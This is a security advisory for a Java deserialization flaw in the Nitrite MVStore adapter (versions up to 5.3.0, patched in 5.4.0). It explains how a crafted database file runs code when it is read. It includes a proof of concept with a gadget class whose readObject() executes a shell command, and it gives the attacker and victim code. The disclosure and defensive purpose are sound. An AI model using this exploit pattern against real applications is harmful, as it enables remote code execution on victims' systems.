---
title: Unfiltered Java deserialization in the native MVStore read path
summary: A database file written by someone else can run their code when your app opens it with Nitrite and reads it, as long as a usable gadget class is on the classpath.
ghsa: GHSA-7w7v-2j76-mqwp
repo: nitrite/nitrite-java
severity: low
cwes: [CWE-502]
ecosystem: maven
packages:
  - { name: 'org.dizitart:nitrite-mvstore-adapter', affected: '<= 5.3.0', patched: 5.4.0 }
fixes:
  - https://github.com/nitrite/nitrite-java/commit/399799514fd876369593c0a9888f1f45d7c8baed
credits:
  - { login: NotAFlightRisk, role: reporter }
  - { login: anidotnet, role: coordinator }
  - { login: anidotnet, role: remediation_developer }
timeline:
  - { date: 2026-10-01, event: reported }
  - { date: 2026-10-05, event: patched }
  - { date: 2026-10-05, event: released, note: 5.4.0 }
  - { date: 2026-10-18, event: published }
links:
  - { label: 5.4.0 release notes, url: 'https://github.com/nitrite/nitrite-java/releases/tag/v5.4.0' }
---

## Summary

When a file-backed Nitrite database is opened and read, the MVStore adapter reconstructs stored document and index values with plain Java deserialization and no class filter. An application that opens a database file influenced by an untrusted party - a restore or import feature, or a synced or shared `.db` - therefore deserializes attacker-chosen classes during an ordinary `find()`, running their `readObject()` callbacks; with a gadget class on the application's classpath that's the precondition for remote code execution. GHSA-9297-g93h-86gg added an allowlist to the legacy v1 migration path only, but the native read path - reached on every file open, with no migration - has none.

## Proof of concept

`NitriteMVStore.openMVMap` opens every map with `new MVMap.Builder<>()` and no value type, so H2 falls back to `ObjectDataType`; a `Document` (and `IndexMeta`, `DBValue`, ...) is stored with Java serialization and read back through a plain `ObjectInputStream`. Reproduced end to end on published `org.dizitart:nitrite:5.3.0` + `nitrite-mvstore-adapter:5.3.0` (pulls `com.h2database:h2-mvstore:2.4.240`), two separate JVMs.

A stand-in gadget, present on the reader's classpath (as commons-collections etc. often are):

```java
public class PwnGadget implements Serializable {
    String markerPath;
    private void readObject(ObjectInputStream in) throws Exception {
        in.defaultReadObject();
        Runtime.getRuntime().exec(new String[]{"/bin/sh", "-c", "echo pwned > " + markerPath});
    }
}
```

Attacker writes an ordinary database file (default config, public API):

```java
Nitrite db = Nitrite.builder().loadModule(MVStoreModule.withConfig().filePath(path).build()).openOrCreate();
db.getCollection("notes").insert(Document.createDocument("payload", gadget));
db.commit();
db.close();
```

Victim opens that file and reads it with the documented default API, never naming the gadget:

```java
Nitrite db = Nitrite.builder().loadModule(MVStoreModule.withConfig().filePath(path).build()).openOrCreate();
for (Document doc : db.getCollection("notes").find()) { /* ... */ }
```

`PwnGadget.readObject()` runs inside the victim's `find()` and the marker file appears, confirming attacker code executed during the read.

## Impact

Any application that opens a Nitrite database whose bytes may come from, or be influenced by, an untrusted source is exposed: a "restore backup" or "import" feature that accepts an uploaded `.db`, or a database file that travels between devices or users. The read path instantiates arbitrary `Serializable` classes and invokes their deserialization callbacks, so a suitable gadget on the classpath yields remote code execution, and even without one the uncontrolled instantiation is a serious primitive. This is the same weakness class the project rated critical for the v1 migration path (GHSA-9297, CWE-502); the fix there was scoped to the migration path, leaving the native read path - the one a current restore/import feature actually exercises - unprotected.

## Caveat

Realising code execution needs both an attacker-influenced database file reaching an open, and a gadget class on the embedding application's classpath - the standard CWE-502 preconditions, identical to those accepted for GHSA-9297. An application that has configured a strict process-wide JEP 290 filter (`jdk.serialFilter`) is protected, but that is not the default and the adapter sets no filter of its own on this path, unlike the v1 path.
